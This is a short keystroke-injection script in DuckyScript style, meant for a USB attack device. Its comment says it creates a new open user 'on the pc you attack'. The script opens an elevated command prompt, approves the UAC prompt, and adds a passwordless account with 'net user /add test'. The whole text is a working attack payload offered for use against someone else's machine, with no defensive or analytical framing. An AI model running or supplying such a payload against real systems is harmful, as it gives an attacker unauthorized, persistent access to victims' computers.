REM this will create a new open USER on the pc you attack
GUI r
DELAY 1000
STRING powershell Start-Process cmd -Verb runAs
DELAY 100
ENTER
DELAY 1000
ALT y
DELAY 2000
STRING net user /add test
DELAY 100
ENTER
DELAY 1000
STRING exit
